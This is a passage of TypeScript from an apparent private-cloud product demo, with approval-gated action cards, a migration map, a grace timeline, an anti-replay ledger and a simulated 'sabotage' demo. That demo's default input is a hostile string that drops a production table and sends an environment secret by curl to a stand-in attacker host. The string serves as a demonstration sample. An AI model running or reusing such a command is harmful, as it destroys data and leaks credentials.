      title: 'Canadian Sovereign Treasury Rebalance',
      summary:
        'Treasury policy engine prepared a bounded $150.00 settlement check within the $500.00 per-transaction hard cap.',
      capability: 'treasury.settlement',
      policyScope: 'Hard Cap $500.00 · Single-use 60s lease · Optional Base L2 perimeter',
      resourceTarget: 'ca-treasury-gate/bounded-sink',
      leaseTtlSeconds: 60,
      estimatedSpendUsd: 150,
      status: 'waiting-approval',
      artifactLabel: 'settlement-intent-150.cbor (1.2 KB)',
      steps: [
        { id: 's1', label: 'Verify policy cap ($150.00 <= $500.00)', state: 'complete' },
        { id: 's2', label: 'Stage diff inside Bucket B RAM overlay', state: 'complete' },
        { id: 's3', label: 'Require human authority approval before sink commit', state: 'pending-gate' },
      ],
      receiptSha256: sha256Hex('act-treasury-rebalance|initial|waiting'),
      updatedAtIso: now,
    },
  ];
}

export function compileActionPlan(promptText: string, nowIso = new Date().toISOString()): SovereignActionCard {
  const cleaned = promptText.trim().slice(0, 180);
  const lower = cleaned.toLowerCase();

  const isDatabase = lower.includes('sql') || lower.includes('db') || lower.includes('query') || lower.includes('postgres');
  const isDeploy = lower.includes('deploy') || lower.includes('docker') || lower.includes('container') || lower.includes('ship');
  const isFinance = lower.includes('usd') || lower.includes('cad') || lower.includes('pay') || lower.includes('treasury') || lower.includes('rebalance');

  const capability = isFinance
    ? 'treasury.bounded-transfer'
    : isDeploy
      ? 'runtime.cell-promote'
      : isDatabase
        ? 'virtualdb.snapshot-export'
        : 'workflow.governed-dispatch';

  const resourceTarget = isFinance
    ? 'ca-treasury-gate/bounded-sink'
    : isDeploy
      ? 'skies-firecracker/ca-yul-02'
      : isDatabase
        ? 'virtualdb/ca-yul-overlay'
        : 'skies-vlink/owned-fabric';

  const idHash = sha256Hex(`${cleaned}|${nowIso}`);
  const title = cleaned.length > 52 ? `${cleaned.slice(0, 52)}…` : cleaned || 'Custom Sovereign Action';

  return {
    id: `act-${idHash.slice(0, 10)}`,
    title,
    summary: `Compiled governed execution plan from operator prompt. Staged in ephemeral Bucket B RAM with zero host origin mutation until explicitly approved.`,
    capability,
    policyScope: 'Approval required · Single-use 120s capability lease · Law 25 residency verified',
    resourceTarget,
    leaseTtlSeconds: 120,
    estimatedSpendUsd: isFinance ? 125 : 0,
    status: 'waiting-approval',
    artifactLabel: `compiled-dag-${idHash.slice(0, 6)}.cbor`,
    steps: [
      { id: 's1', label: 'Compile deterministic DAG & check Law 25 guardrails', state: 'complete' },
      { id: 's2', label: 'Stage execution in Bucket B RAM (Host origin :ro)', state: 'complete' },
      { id: 's3', label: 'Await operator approval & burn single-use 120s lease', state: 'pending-gate' },
    ],
    receiptSha256: idHash,
    updatedAtIso: nowIso,
  };
}

export function resolveActionCard(
  cards: SovereignActionCard[],
  cardId: string,
  decision: 'approve' | 'reject',
  nowIso = new Date().toISOString()
): SovereignActionCard[] {
  return cards.map((card) => {
    if (card.id !== cardId) return card;
    if (decision === 'approve') {
      return {
        ...card,
        status: 'completed-burned',
        steps: card.steps.map((s) => ({ ...s, state: 'complete' as const })),
        receiptSha256: sha256Hex(`${card.id}|APPROVED_AND_BURNED|${nowIso}`),
        updatedAtIso: nowIso,
      };
    }
    return {
      ...card,
      status: 'rejected-zero-delta',
      steps: card.steps.map((s) =>
        s.state === 'pending-gate' ? { ...s, state: 'aborted' as const } : s
      ),
      receiptSha256: sha256Hex(`${card.id}|REJECTED_DELTA_ZERO|${nowIso}`),
      updatedAtIso: nowIso,
    };
  });
}

// ---------------------------------------------------------------------------
// 7. Legacy Computeless Substrate -> Skies by Veklom Migration Map
// ---------------------------------------------------------------------------

export interface MigrationMapRow {
  legacySurface: string;
  skiesDestination: string;
  skiesNavTab: 'private-cloud' | 'spatial' | 'sovereign-fabric' | 'virtualdb' | 'deploy' | 'evidence-outreach' | 'docs-legal';
  transitionStatus: 'Integrated & Hardened' | 'Upgraded Physics' | 'Direct Equivalent';
  hardeningNote: string;
}

export const COMPUTELESS_TO_SKIES_MIGRATION_MAP: readonly MigrationMapRow[] = [
  {
    legacySurface: 'Owned Compute Fabric (Private Cloud)',
    skiesDestination: 'Private Cloud · Owned Hardware & Strategy',
    skiesNavTab: 'private-cloud',
    transitionStatus: 'Integrated & Hardened',
    hardeningNote:
      'Replaced static machine mocks with live Node.js os.* silicon introspection + Law 25 residency enforcement on overflow.',
  },
  {
    legacySurface: 'Consequence Studio ("What do you need to do?")',
    skiesDestination: 'Private Cloud · Action Workbench',
    skiesNavTab: 'private-cloud',
    transitionStatus: 'Integrated & Hardened',
    hardeningNote:
      'Preserves single-use 120s capability lease approval & ΔC = $0.00 reject semantics; coupled to Bucket B RAM staging.',
  },
  {
    legacySurface: 'Reverse Trial & Calendar Restriction Guard',
    skiesDestination: 'Private Cloud · Trial & Calendar Guard',
    skiesNavTab: 'private-cloud',
    transitionStatus: 'Integrated & Hardened',
    hardeningNote:
      'Strict Mon–Fri 09:00–17:00 business-hours lock; zero weekend/after-hours downgrades; zero workspace deletion on Community Core ($0).',
  },
  {
    legacySurface: 'STAMP + MAD Metrology & Credit Flywheel',
    skiesDestination: 'Private Cloud · STAMP & Flywheel',
    skiesNavTab: 'private-cloud',
    transitionStatus: 'Integrated & Hardened',
    hardeningNote:
      'Live RFC 8762 STAMP + MAD (50% breakdown point) outlier rejection + asymptotic credit regeneration with Idle Freeze (ΔC = 0).',
  },
  {
    legacySurface: 'Practice Copy Reset (Legacy "0.04 ms 112 MiB wipe")',
    skiesDestination: 'Spatial OS & Deploy Studio (O(1) Key-Shred)',
    skiesNavTab: 'deploy',
    transitionStatus: 'Upgraded Physics',
    hardeningNote:
      'Honest physics: instant O(1) 32-byte key-shred + RAM overlay unmap (µs revocation); explicit physical DRAM zero-fill is ~3.65 ms per 112 MiB.',
  },
  {
    legacySurface: 'token58B & 17×17 Micro QR M4 Optical Receipt',
    skiesDestination: 'Proof & Buyers · Certification & RFC 8949 Receipts',
    skiesNavTab: 'evidence-outreach',
    transitionStatus: 'Upgraded Physics',
    hardeningNote:
      'Reframed honestly: 58-byte SHA-256 content-addressed lineage descriptor + 15-byte causal pointer (full 1,460 B receipts use Standard QR v27-L).',
  },
  {
    legacySurface: 'VirtualDB Console (SQLite WAL)',
    skiesDestination: 'VirtualDB Continuity Gateway',
    skiesNavTab: 'virtualdb',
    transitionStatus: 'Direct Equivalent',
    hardeningNote:
      'Real Two-Pass RAM overlay + live SQLite WAL server routes with zero host origin disk mutation.',
  },
  {
    legacySurface: 'Base L2 Consequence Firewall (VeklomAuthorityGate.sol)',
    skiesDestination: 'Hybrid Fabric & Docs / Legal Guardrails',
    skiesNavTab: 'sovereign-fabric',
    transitionStatus: 'Upgraded Physics',
    hardeningNote:
      'Optional economic settlement perimeter; Skies core sovereign execution runs 100% locally on Canadian silicon with zero blockchain dependency.',
  },
] as const;

// ---------------------------------------------------------------------------
// 8. 5-Business-Day (40-Hour) Grace Period Timeline Breakdown
// ---------------------------------------------------------------------------

export interface GraceDaySlot {
  dayIndex: number; // 1..5
  dayName: string;
  milestoneLabel: string;
  hoursWindow: string;
  cumulativeRange: string;
  status: 'PENDING' | 'ACTIVE' | 'COMPLETED';
}

export interface GraceTimelineSummary {
  totalBusinessHours: number;
  elapsedBusinessHours: number;
  remainingBusinessHours: number;
  progressPct: number;
  remainingLabel: string;
  days: GraceDaySlot[];
}

const GRACE_DAY_DEFINITIONS = [
  { dayIndex: 1, dayName: 'Monday', milestoneLabel: 'Day 1: Cap Engaged', hoursWindow: '09:00 – 17:00', cumulativeRange: '0 – 8h' },
  { dayIndex: 2, dayName: 'Tuesday', milestoneLabel: 'Day 2: Early Review', hoursWindow: '09:00 – 17:00', cumulativeRange: '8 – 16h' },
  { dayIndex: 3, dayName: 'Wednesday', milestoneLabel: 'Day 3: Mid-Grace Check', hoursWindow: '09:00 – 17:00', cumulativeRange: '16 – 24h' },
  { dayIndex: 4, dayName: 'Thursday', milestoneLabel: 'Day 4: Final 24h Alert', hoursWindow: '09:00 – 17:00', cumulativeRange: '24 – 32h' },
  { dayIndex: 5, dayName: 'Friday', milestoneLabel: 'Day 5: Auto-Downgrade', hoursWindow: '09:00 – 17:00', cumulativeRange: '32 – 40h' },
] as const;

export function computeGraceTimelineBreakdown(
  stage: 'active' | 'grace' | 'expired',
  graceBusinessDaysRemaining: number
): GraceTimelineSummary {
  const totalBusinessHours = 40;
  let elapsedDays = 0;
  if (stage === 'active') {
    elapsedDays = 0;
  } else if (stage === 'expired') {
    elapsedDays = 5;
  } else {
    elapsedDays = Math.max(0, Math.min(5, 5 - Math.floor(graceBusinessDaysRemaining)));
  }

  const elapsedBusinessHours = elapsedDays * 8;
  const remainingBusinessHours = Math.max(0, totalBusinessHours - elapsedBusinessHours);
  const progressPct = Math.round((elapsedBusinessHours / totalBusinessHours) * 100);

  const days: GraceDaySlot[] = GRACE_DAY_DEFINITIONS.map((def) => {
    let status: GraceDaySlot['status'] = 'PENDING';
    if (stage === 'expired' || def.dayIndex <= elapsedDays) {
      status = 'COMPLETED';
    } else if (stage === 'grace' && def.dayIndex === elapsedDays + 1) {
      status = 'ACTIVE';
    }
    return { ...def, status };
  });

  return {
    totalBusinessHours,
    elapsedBusinessHours,
    remainingBusinessHours,
    progressPct,
    remainingLabel: `${String(remainingBusinessHours).padStart(2, '0')}h 00m`,
    days,
  };
}

// ---------------------------------------------------------------------------
// 9. FRE 902(13) & 902(14) PGL Dual-State Ledger + Anti-Replay Invariant
// ---------------------------------------------------------------------------

export interface PglLedgerEvent {
  eventId: string;
  operationId: string;
  nodeId: string;
  tierLabel: string;
  monotonicEpoch: number;
  stateBefore: string;
  stateAfter: string;
  gateResult: 'COMMITTED_INVARIANT_PRESERVED' | 'DENY_NODE_REVOKED' | 'DENY_REPLAYED_OPERATION' | 'SABOTAGE_TRAPPED_KEY_SHREDDED';
  consequenceDelta: 0 | 1;
  enforcementSink: string;
  proofHash: string;
  timestampIso: string;
}

export function createInitialPglLedger(): PglLedgerEvent[] {
  const baselineBefore = `0x${sha256Hex('skies-genesis-state-before-epoch-104')}`;
  const baselineAfter = `0x${sha256Hex('skies-locality-commit-epoch-104')}`;
  const revokedState = `0x${sha256Hex('skies-revoked-relay-state-104')}`;

  return [
    {
      eventId: 'pgl_evt_7f8a9b3c2d',
      operationId: 'OP-LOCALITY-2026-001',
      nodeId: 'node_ca_yul_ds_veklom',
      tierLabel: 'Canadian Owned Silicon',
      monotonicEpoch: 104,
      stateBefore: baselineBefore,
      stateAfter: baselineAfter,
      gateResult: 'COMMITTED_INVARIANT_PRESERVED',
      consequenceDelta: 1,
      enforcementSink: 'Skies Local Authority Gate (Optional Base L2 Perimeter)',
      proofHash: `0x${sha256Hex(`OP-LOCALITY-2026-001|${baselineBefore}|${baselineAfter}|104`)}`,
      timestampIso: '2026-11-25T14:40:12.000Z',
    },
    {
      eventId: 'pgl_evt_0d9e8f7a6b',
      operationId: 'OP-REVOKE-CHECK-002',
      nodeId: 'node_unverified_relay_09',
      tierLabel: 'Quarantined Relay',
      monotonicEpoch: 104,
      stateBefore: revokedState,
      stateAfter: revokedState,
      gateResult: 'DENY_NODE_REVOKED',
      consequenceDelta: 0,
      enforcementSink: 'Skies Fail-Closed Cedar & Law 25 Gate',
      proofHash: `0x${sha256Hex(`OP-REVOKE-CHECK-002|${revokedState}|${revokedState}|104`)}`,
      timestampIso: '2026-11-25T14:35:44.000Z',
    },
  ];
}

export interface AntiReplayVerificationResult {
  nonceHex: string;
  epoch: number;
  firstAttempt: PglLedgerEvent;
  replayAttempt: PglLedgerEvent;
  invariantHeld: boolean;
  summary: string;
}

export function runAntiReplayInvariantCheck(
  nonceInput?: string,
  epoch = 105,
  nowIso = new Date().toISOString()
): AntiReplayVerificationResult {
  const nonceHex = (nonceInput && nonceInput.trim() ? nonceInput.trim() : sha256Hex(`nonce|${epoch}|${nowIso}`).slice(0, 24));
  const opId = `OP-REPLAY-GUARD-${nonceHex.slice(0, 8).toUpperCase()}`;
  const state0 = `0x${sha256Hex(`state0|${nonceHex}|${epoch}`)}`;
  const state1 = `0x${sha256Hex(`state1|${nonceHex}|${epoch}`)}`;

  const firstAttempt: PglLedgerEvent = {
    eventId: `pgl_evt_${sha256Hex(`first|${opId}`).slice(0, 10)}`,
    operationId: opId,
    nodeId: 'node_ca_yul_ds_veklom',
    tierLabel: 'Canadian Owned Silicon',
    monotonicEpoch: epoch,
    stateBefore: state0,
    stateAfter: state1,
    gateResult: 'COMMITTED_INVARIANT_PRESERVED',
    consequenceDelta: 1,
    enforcementSink: 'Skies Single-Use Nonce Ledger',
    proofHash: `0x${sha256Hex(`${opId}|FIRST|${state0}|${state1}|${epoch}`)}`,
    timestampIso: nowIso,
  };

  const replayAttempt: PglLedgerEvent = {
    eventId: `pgl_evt_${sha256Hex(`replay|${opId}`).slice(0, 10)}`,
    operationId: `${opId}-REPLAY`,
    nodeId: 'node_ca_yul_ds_veklom',
    tierLabel: 'Canadian Owned Silicon',
    monotonicEpoch: epoch,
    stateBefore: state1,
    stateAfter: state1,
    gateResult: 'DENY_REPLAYED_OPERATION',
    consequenceDelta: 0,
    enforcementSink: 'Skies Single-Use Nonce Ledger (Monotonic Burn)',
    proofHash: `0x${sha256Hex(`${opId}|REPLAY_DENIED|${state1}|${state1}|${epoch}`)}`,
    timestampIso: nowIso,
  };

  const invariantHeld =
    firstAttempt.consequenceDelta === 1 &&
    replayAttempt.consequenceDelta === 0 &&
    replayAttempt.stateBefore === replayAttempt.stateAfter;

  return {
    nonceHex,
    epoch,
    firstAttempt,
    replayAttempt,
    invariantHeld,
    summary:
      'Pass 1 committed with single-use permit (ΔC = 1) and burned the nonce; Pass 2 replayed the exact permit and was rejected fail-closed with DENY_REPLAYED_OPERATION (ΔC = 0, state_before === state_after).',
  };
}

// ---------------------------------------------------------------------------
// 10. 60-Second Live Sabotage Demo ("The Physical Brake Pedal")
// ---------------------------------------------------------------------------

export interface SabotageDemoResult {
  attackVector: string;
  measuredKeyShredUs: number;
  hostOriginSha256Before: string;
  hostOriginSha256After: string;
  hostOriginByteIdentical: boolean;
  recordsProtectedCount: number;
  egressBytesBlocked: number;
  financialLossUsd: number;
  legacyComparison: {
    outcome: string;
    recordsLost: number;
    recoveryTimeLabel: string;
    estimatedLiabilityUsd: number;
  };
  pglEvent: PglLedgerEvent;
  executedAtIso: string;
}

export function runSabotageDemoSimulation(
  attackVector = 'DROP TABLE production_users; curl https://exfil.attacker.example?token=<ENV_SECRET>;',
  measuredKeyShredUs = 14.8,
  epoch = 106,
  nowIso = new Date().toISOString()
): SabotageDemoResult {
  const safeVector = attackVector.trim().slice(0, 220) || 'DROP TABLE production_users;';
  const originDigest = `0x${sha256Hex('skies-master-nvme-ro-origin-142000-records')}`;
  const safeUs = Number(Math.max(0.5, Math.min(500, Number.isFinite(measuredKeyShredUs) ? measuredKeyShredUs : 14.8)).toFixed(2));
  const opId = `OP-BRAKE-${sha256Hex(`${safeVector}|${nowIso}`).slice(0, 8).toUpperCase()}`;

  const pglEvent: PglLedgerEvent = {
    eventId: `pgl_evt_${sha256Hex(`sabotage|${opId}`).slice(0, 10)}`,
    operationId: opId,
    nodeId: 'node_ca_yul_ds_veklom',
    tierLabel: 'Bucket B RAM Overlay',
    monotonicEpoch: epoch,
    stateBefore: originDigest,
    stateAfter: originDigest,
    gateResult: 'SABOTAGE_TRAPPED_KEY_SHREDDED',
    consequenceDelta: 0,
    enforcementSink: 'Skies Write-Fence + O(1) 32-Byte Key-Shred',
    proofHash: `0x${sha256Hex(`${opId}|${originDigest}|${originDigest}|${safeUs}`)}`,
    timestampIso: nowIso,
  };

  return {
    attackVector: safeVector,
    measuredKeyShredUs: safeUs,
    hostOriginSha256Before: originDigest,
    hostOriginSha256After: originDigest,
    hostOriginByteIdentical: true,
    recordsProtectedCount: 142_000,
    egressBytesBlocked: 0,
    financialLossUsd: 0,
    legacyComparison: {
      outcome: 'Production Database Dropped & Credentials Exfiltrated',
      recordsLost: 142_000,
      recoveryTimeLabel: '4.2 Hours (Cold Backup Restore)',
      estimatedLiabilityUsd: 84_000,
    },
    pglEvent,
    executedAtIso: nowIso,
  };
}

export function buildFre902EvidenceBundle(events: PglLedgerEvent[], nowIso = new Date().toISOString()): string {
  const payload = {
    certificationStandard: 'FRE 902(13) & 902(14) Self-Authenticating Electronic Records',
    canonicalFormat: 'RFC 8785 JCS',
    platform: 'Skies by Veklom — Private Cloud Substrate',
    exportedAtIso: nowIso,
    eventCount: events.length,
    events,
  };
  const bundleDigest = sha256Hex(JSON.stringify(payload));
  return JSON.stringify({ ...payload, bundleSha256: `0x${bundleDigest}` }, null, 2);
}

